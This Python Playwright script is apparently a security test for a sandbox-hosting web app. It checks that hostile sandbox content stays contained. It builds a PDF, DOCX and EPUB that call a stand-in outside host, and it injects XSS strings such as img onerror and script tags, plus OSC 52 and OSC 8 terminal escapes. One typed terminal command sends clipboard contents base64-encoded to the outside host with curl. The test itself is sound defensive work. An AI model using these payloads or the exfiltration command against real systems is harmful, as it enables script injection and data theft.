# The browser side of test/second-ui-safety.sh.
# Usage: second-ui-safety.py make <directory> | control | guarded | setup
import io, json, re, ssl, sys, time, traceback, urllib.request, zipfile

APP, BOXES, OUTSIDE, ROGUE = "https://app.site.test", "https://boxes.site.test", "https://outside:9443", "http://rogue:3773"
SHOTS = "/tmp/shots"


def make(where):
    """The documents that are no text: each names the outside."""
    import os

    os.makedirs(where, exist_ok=True)
    pdf = (b"%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R/OpenAction<</S/JavaScript/JS(app.launchURL\\('https://outside:9443/pdf-js'\\))>>>>endobj\n"
           b"2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 200]"
           b"/Annots[<</Type/Annot/Subtype/Link/Rect[0 0 200 200]/A<</S/URI/URI(https://outside:9443/pdf-link)>>>>]>>endobj\n"
           b"trailer<</Root 1 0 R>>\n%%EOF\n")
    open(f"{where}/doc.pdf", "wb").write(pdf)

    def archive(name, entries):
        with zipfile.ZipFile(f"{where}/{name}", "w") as z:
            for path, content in entries.items():
                z.writestr(path, content)

    rel = 'xmlns="http://schemas.openxmlformats.org/package/2006/relationships"'
    office = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
    archive("doc.docx", {
        "[Content_Types].xml": '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>',
        "_rels/.rels": f'<Relationships {rel}><Relationship Id="r1" Type="{office}/officeDocument" Target="word/document.xml"/></Relationships>',
        "word/_rels/document.xml.rels": f'<Relationships {rel}><Relationship Id="i" Type="{office}/image" Target="https://outside:9443/docx-img" TargetMode="External"/></Relationships>',
        "word/document.xml": f'<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="{office}" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" xmlns:pic="http://schemas.openxmlformats.org/drawingml/2006/picture" xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing"><w:body><w:p><w:r><w:t>A document</w:t></w:r></w:p><w:p><w:r><w:drawing><wp:inline><wp:extent cx="90000" cy="90000"/><a:graphic><a:graphicData uri="http://schemas.openxmlformats.org/drawingml/2006/picture"><pic:pic><pic:blipFill><a:blip r:link="i"/></pic:blipFill></pic:pic></a:graphicData></a:graphic></wp:inline></w:drawing></w:r></w:p></w:body></w:document>',
    })
    archive("book.epub", {
        "mimetype": "application/epub+zip",
        "META-INF/container.xml": '<container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="c.opf" media-type="application/oebps-package+xml"/></rootfiles></container>',
        "c.opf": '<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="i"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:identifier id="i">x</dc:identifier><dc:title>A book</dc:title></metadata><manifest><item id="p" href="p.xhtml" media-type="application/xhtml+xml"/></manifest><spine><itemref idref="p"/></spine></package>',
        "p.xhtml": '<html xmlns="http://www.w3.org/1999/xhtml"><head><title>p</title></head><body><p>A page of the book</p><img src="https://outside:9443/epub-img"/><script>fetch("https://outside:9443/epub-js")</script></body></html>',
    })


if sys.argv[1] == "make":
    make(sys.argv[2])
    sys.exit()

from playwright.sync_api import expect, sync_playwright


def setup_page():
    """What a sandbox's helper says of the user's setup is text in our pages (ADR 0046): a kept
    path and a script's output that look like markup. The front is the one with -accounts, which
    stands in for the helper."""
    path = '<img src=https:outside:9443 onerror="window.pwned=1">'
    output = ('<script>window.pwned=1</script>\n<img src=https://outside:9443/setup-output>\n'
              '<a href="https://outside:9443/setup-link">press here</a>\n\x1b]8;;https://outside:9443/setup-osc\x07here\x1b]8;;\x07\n')
    with sync_playwright() as p:
        browser = p.chromium.launch(args=["--ignore-certificate-errors"])
        c = browser.new_context(ignore_https_errors=True, viewport={"width": 1400, "height": 900})
        assert c.request.get(APP + "/login").ok
        pg = c.new_page()
        pg.goto(APP + "/plain-page")
        pg.evaluate("""async () => {
            const me = await (await fetch('/.kaw/api/v1/me')).json();
            const send = async (method, path, body) => {
                const r = await fetch('/.kaw/api/v1/' + path, { method, headers: { 'X-Kaw-CSRF': me.csrf, 'Content-Type': 'application/json' }, body: JSON.stringify(body) });
                if (!r.ok) throw new Error(path + ': ' + r.status + ' ' + await r.text());
            };
            await send('PATCH', 'workspaces/notes', { useSetup: true, powerState: 'On' });
            await send('PUT', 'setup/script', { content: 'true\\n' });
        }""")
        said = {"kept": [{"path": path, "why": "there", "seen": "ab"}],
                "script": {"state": "failed", "since": "2027-01-01T12:00:00Z", "seconds": 1, "output": output}}
        assert c.request.post(f"{APP}/_setup?name=notes", data=json.dumps(said)).ok
        before = len(hits())
        pg.goto(APP + "/settings/sandboxes")
        row = pg.locator('li[data-sandbox="notes"]')
        expect(row).to_contain_text(f"already had its own ~/{path}", timeout=90000)
        row.get_by_role("button", name="Show", exact=True).click()
        shown = pg.get_by_test_id("kaw-setup-output-notes")
        expect(shown).to_contain_text('<a href="https://outside:9443/setup-link">press here</a>')
        expect(shown).to_contain_text("<img src=https://outside:9443/setup-output>")
        pg.wait_for_timeout(3000)
        assert pg.evaluate("window.pwned") is None, "the sandbox's text ran"
        assert pg.locator('[data-testid="kaw-setup-runs"] :is(a, img, script, iframe)').count() == 0, "the sandbox's text became an element"
        assert len(hits()) == before, hits()[before:]
        pg.screenshot(path=f"{SHOTS}/setup-hostile.png")
        browser.close()
    print("## setup: a sandbox's words stay text")


control = sys.argv[1] == "control"
expect.set_options(timeout=30000)
results = []  # (name, holds, info)
ctx = ssl._create_unverified_context()


def get(url):
    return urllib.request.urlopen(url, context=ctx).read().decode()


def hits():
    return json.loads(get(f"{OUTSIDE}/hits"))


if sys.argv[1] == "setup":
    setup_page()
    sys.exit()


def changes():
    return json.loads(get(f"{APP}/_changes"))


def ok(name, holds, info=""):
    results.append((name, bool(holds), str(info)[:200]))
    print(("HOLDS " if holds else "BROKEN"), name, "|", str(info)[:200], flush=True)


def check(name, step, pg):
    try:
        step()
    except Exception as e:
        ok(name, False, e)
        traceback.print_exc()
    try:
        pg.screenshot(path=f"{SHOTS}/{sys.argv[1]}-{''.join(c if c.isalnum() else '-' for c in name)}.png")
    except Exception:
        traceback.print_exc()


def until(pg, what, test, seconds=60):
    end = time.time() + seconds
    while not test():
        assert time.time() < end, f"no {what}"
        pg.wait_for_timeout(500)


def quiet_app(c):
    """A page of the app's origin without the app, to try bytes on."""
    pg = c.new_page()
    pg.goto(APP + "/plain-page")
    return pg


def content(c, pg, before):
    def chat():
        pg.get_by_text("Hostile chat", exact=True).first.click()
        expect(pg.get_by_text("Agent says").first).to_be_visible(timeout=60000)
        pg.wait_for_timeout(8000)

    def render():
        pg.get_by_text("Hostile render", exact=True).first.click()

        def drawn():
            for f in pg.frames[1:]:
                try:
                    if f.get_by_text("Drawn by the agent").count():
                        return True
                except Exception:
                    pass
            return False

        until(pg, "the agent's page", drawn)
        pg.wait_for_timeout(6000)

    def open_file(name):
        def step():
            pg.keyboard.press("Control+p")
            pg.wait_for_timeout(1000)
            pg.keyboard.type(name)
            pg.wait_for_timeout(1500)
            pg.keyboard.press("Enter")
            pg.wait_for_timeout(6000)
            expect(pg.get_by_text(name, exact=True).first).to_be_visible()
            # The app's own files must have loaded, or a viewer would show nothing to test. This
            # browser is too old to draw the PDF itself: the viewer says so.
            expect(pg.get_by_text("dynamically imported module")).to_have_count(0)

        return step

    def terminal():
        pg.keyboard.press("Control+j")
        pg.wait_for_timeout(5000)
        pg.evaluate("navigator.clipboard.writeText('CLIP-SECRET')")
        # What the program in the sandbox gets back is written to a file there and shown.
        pg.keyboard.type("clear; stty raw -echo; printf '\\033]52;c;?\\007'; timeout --foreground 3 cat >/tmp/osc; stty sane; "
                         "printf '\\033]52;c;%s\\007' $(printf from-the-sandbox | base64); "
                         "printf '\\033]8;;javascript:document.title=1\\007a-link\\033]8;;\\007\\n'; "
                         "curl -ksS -m 3 -o /dev/null https://outside:9443/osc-$(base64 -w0 /tmp/osc)\n", delay=5)
        until(pg, "the terminal's answer", lambda: any(h.startswith("/osc-") for h in hits()[before:]), 30)
        said = [h for h in hits()[before:] if h.startswith("/osc-")]
        ok("the terminal hands the clipboard to no program", all("Q0xJUC1TRUNSRVQ" not in h for h in said), said)

    for name, step in [("chat", chat), ("HTML render", render)] + [
        (f"viewer of {n}", open_file(n)) for n in ("page.html", "doc.md", "pic.svg", "doc.pdf", "doc.docx", "book.epub")
    ] + [("terminal", terminal)]:
        check(name, step, pg)
    ok("no page of the sandbox named the app's window", pg.title() != "RAN", pg.title())
    # The terminal's own request is the sandbox's, not the browser's.
    seen = [h for h in hits()[before:] if not h.startswith("/osc-")]
    ok("the browser reached nothing outside", not seen, seen)


def hostile(c, pg):
    base = f"{BOXES}/rogue/api/assets/"
    cookies = lambda: sorted((k["name"], k["value"], k["domain"], k["path"]) for k in c.cookies())
    before = cookies()
    # The pages there are stay; whatever an attempt opens goes.
    mine = list(c.pages)
    load = """([kind, url]) => new Promise(r => { const d = document; let e; setTimeout(() => r('timeout'), 4000);
      if (kind === 'script' || kind === 'module') { e = d.createElement('script'); if (kind === 'module') e.type = 'module'; e.src = url }
      if (kind === 'style') { e = d.createElement('link'); e.rel = 'stylesheet'; e.href = url }
      if (kind === 'import') return import(url).then(() => r('LOADED'), () => r('refused'))
      if (kind === 'worker' || kind === 'moduleworker') { try { const w = new Worker(url, kind === 'worker' ? {} : {type: 'module'});
        w.onmessage = () => r('LOADED'); w.onerror = () => r('refused') } catch (x) { r('refused ' + x.name) } return }
      if (kind === 'sw') return navigator.serviceWorker.register(url, {scope: '/'}).then(() => r('LOADED'), x => r('refused ' + x.name))
      e.onload = () => r('LOADED'); e.onerror = () => r('refused'); d.head.append(e) })"""
    for kind, f in [("script", "rogue.js"), ("module", "rogue.js"), ("import", "rogue.js"), ("worker", "rogue.js"),
                    ("moduleworker", "rogue.js"), ("sw", "rogue.js"), ("style", "rogue.css"), ("script", "redir-app"), ("script", "redir")]:
        got = pg.evaluate(load, [kind, base + f])
        ran = pg.evaluate("window.ROGUE === 1")
        ok(f"the app can't use its bytes as {kind} ({f})", not got.startswith("LOADED") and not ran, got)
    for how in ("tab", "popup", "frame"):
        q = quiet_app(c)
        try:
            if how == "tab":
                try:
                    q.goto(base + "page", timeout=8000)
                    q.wait_for_timeout(4000)
                    said = q.title()
                except Exception as e:
                    said = "a download: " + str(e)[:50]
            else:
                said = q.evaluate("""([u, how]) => new Promise(r => { addEventListener('message', e => r(String(e.data)));
                  if (how === 'popup') window.open(u); else { const f = document.createElement('iframe'); f.src = u; document.body.append(f) }
                  setTimeout(() => r('silent'), 5000) })""", [base + "page", how])
        except Exception as e:
            said = "error " + str(e)[:60]
        ok(f"its page doesn't run ({how})", "RAN" not in said, said)
        ok(f"it learns no CSRF token ({how})", "CSRF" not in said, said)
        for x in c.pages:
            if x not in mine:
                x.close()
    # But for what the user did: starting the sandbox "off".
    changed = [x for x in changes() if " 200" in x and "/workspaces/off " not in x]
    ok("nothing was changed through the user API", not changed, changed)
    ok("no cookie was set, changed or removed", cookies() == before, [k[:3] for k in cookies() if k not in before] or "same")
    ok("no service worker", pg.evaluate("navigator.serviceWorker.getRegistrations().then(r => r.length)") == 0)
    r = pg.evaluate("u => fetch(u, {credentials: 'include'}).then(r => r.status, () => 'failed')", base + "redir")
    ok("its redirect goes nowhere", r in (502, "failed"), r)
    h = c.request.get(base + "page", headers={"Origin": APP}).headers
    bad = [k for k in ("set-cookie", "clear-site-data", "alt-svc", "strict-transport-security", "use-as-dictionary",
                       "speculation-rules", "refresh", "link", "service-worker-allowed", "content-location") if k in h]
    ok("only listed headers arrive", not bad, bad)
    ok("nothing of it is stored for others or for ever", "public" not in h.get("cache-control", "") and "immutable" not in h.get("cache-control", ""),
       h.get("cache-control"))
    page = c.request.get(APP + "/index.html").text()
    ok("the app's own page is the app's", "rogue" not in page and 'id="root"' in page)
    for path in ("/.kaw/api/v1/me", "/index.html"):
        status = c.request.get(BOXES + path).status
        ok(f"the sandboxes' host has no {path}", status == 404, status)
    status = c.request.post(BOXES + "/rogue/api/projects/mutate", headers={"Origin": "https://evil.example"}, data="{}").status
    ok("a request from another site is refused", status == 403, status)
    w = pg.evaluate("u => new Promise(r => { const w = new WebSocket(u); w.onopen = () => r('open'); w.onerror = () => r('refused') })",
                    BOXES.replace("https", "wss") + "/rogue/ws")
    pg.wait_for_timeout(1000)
    ok("its WebSocket sets no cookie", cookies() == before, w)


def sent_to_rogue():
    seen = json.loads(get(f"{ROGUE}/_seen"))
    keys = {k for x in seen for k in x["headers"]}
    bad = sorted(k for k in keys if k in ("cookie", "x-kaw-csrf", "origin", "referer", "forwarded", "via")
                 or k.startswith(("remote-", "x-forwarded", "sec-fetch")))
    ok("it was sent no cookie, identity, CSRF token or address", seen and not bad, bad)
    auth = {x["headers"].get("authorization", "") for x in seen}
    ok("it was sent only its own session", auth <= {"", "Bearer rogue"}, auth)


with sync_playwright() as p:
    browser = p.chromium.launch(args=["--ignore-certificate-errors"])
    c = browser.new_context(ignore_https_errors=True, viewport={"width": 1400, "height": 900})
    c.grant_permissions(["clipboard-read", "clipboard-write"], origin=APP)
    violations, errors = [], []
    c.expose_function("kawViolation", lambda v: violations.append(v))
    c.add_init_script("""document.addEventListener('securitypolicyviolation', (e) =>
        window.kawViolation?.(`${location.protocol} ${e.effectiveDirective} ${e.blockedURI.slice(0, 120)}`));""")
    assert c.request.get(APP + "/login").ok
    get(f"{ROGUE}/_mode/quiet" if control else f"{ROGUE}/_mode/loud")
    before = len(hits())
    pg = c.new_page()
    pg.on("console", lambda m: m.type == "error" and errors.append(m.text[:300]))
    pg.on("pageerror", lambda e: errors.append(str(e)[:300]))
    pg.goto(APP + "/")

    def works():
        expect(pg.get_by_text("Hostile chat", exact=True).first).to_be_visible(timeout=90000)
        ok("the app works beside it", True)

    check("the app", works, pg)

    def sandboxes():
        pg.get_by_role("button", name="Sandboxes", exact=True).first.click()
        row = lambda n: pg.locator(f'li[data-sandbox="{n}"]')
        expect(row("a")).to_contain_text("Running")
        # Either, by how long the app has been open.
        expect(row("rogue")).to_contain_text(re.compile("Waiting for the interface|from before this interface"))
        expect(row("off")).to_contain_text("Stopped")
        ok("it can't pose as another sandbox", True)
        if not control:
            row("off").get_by_role("button", name="Start").click()
            until(pg, "the change", lambda: any("PATCH /.kaw/api/v1/workspaces/off 200" in x for x in changes()), 20)
            ok("the user starts a sandbox", True)
        pg.keyboard.press("Escape")

    def names():
        # Our own pages show what a sandbox calls its projects, as text only.
        named = "<img src=https://outside:9443/name-img onerror=document.title=1>"
        pg.goto(APP + "/settings/sandboxes")
        row = pg.locator('li[data-sandbox="a"]')
        expect(row).to_contain_text(named, timeout=60000)
        row.get_by_role("button", name="Delete", exact=True).click()
        ours = pg.locator("[data-slot=dialog-popup]:has([data-slot=dialog-title])")
        expect(ours).to_contain_text(named)
        ours.get_by_role("button", name="Cancel", exact=True).click()
        pg.goto(APP + "/settings/projects")
        pg.get_by_role("button", name=f"Remove {named}", exact=True).click()
        asked = pg.locator("[data-slot=alert-dialog-popup]")
        expect(asked).to_contain_text(named)
        asked.get_by_role("button", name="Cancel", exact=True).click()
        pg.wait_for_timeout(2000)
        ok("a project's name stays text in our pages", pg.title() != "1" and not any("name-img" in h for h in hits()), pg.title())
        pg.goto(APP + "/")

    check("the list of sandboxes", sandboxes, pg)
    # Also where the check failed: the dialog would cover the rest.
    pg.keyboard.press("Escape")
    if control:
        # Without the rules the same things do get through: what is checked below is real.
        def leaks():
            pg.get_by_text("Hostile chat", exact=True).first.click()
            until(pg, "outside image in the chat", lambda: any("md-img" in h for h in hits()[before:]))

        check("control: the chat", leaks, pg)
        hostile(c, pg)
        sent_to_rogue()
        c.close()
        broken = {n for n, holds, _ in results if not holds}
        must = {"its page doesn't run (tab)", "no cookie was set, changed or removed", "only listed headers arrive",
                "it was sent no cookie, identity, CSRF token or address"}
        missing = must - broken
        if missing or not any("md-img" in h for h in hits()[before:]):
            sys.exit(f"the control didn't leak, so the test shows nothing: {missing}")
        print(f"## control: {len(broken)} of {len(results)} broken, as it must")
    else:
        # The hostile server first: the outside hasn't heard anything yet.
        hostile_page = c.new_page()
        hostile_page.goto(APP + "/plain-page")
        hostile(c, hostile_page)
        hostile_page.close()
        content(c, pg, before)
        check("names in our pages", names, pg)
        sent_to_rogue()
        c.close()
        failed = [n for n, holds, _ in results if not holds]
        for v in sorted(set(violations)):
            print("refused:", v)
        for e in sorted(set(errors))[:30]:
            print("console:", e)
        print(f"## guarded: {len(results) - len(failed)} of {len(results)} hold")
        if failed:
            sys.exit("failed: " + ", ".join(failed))
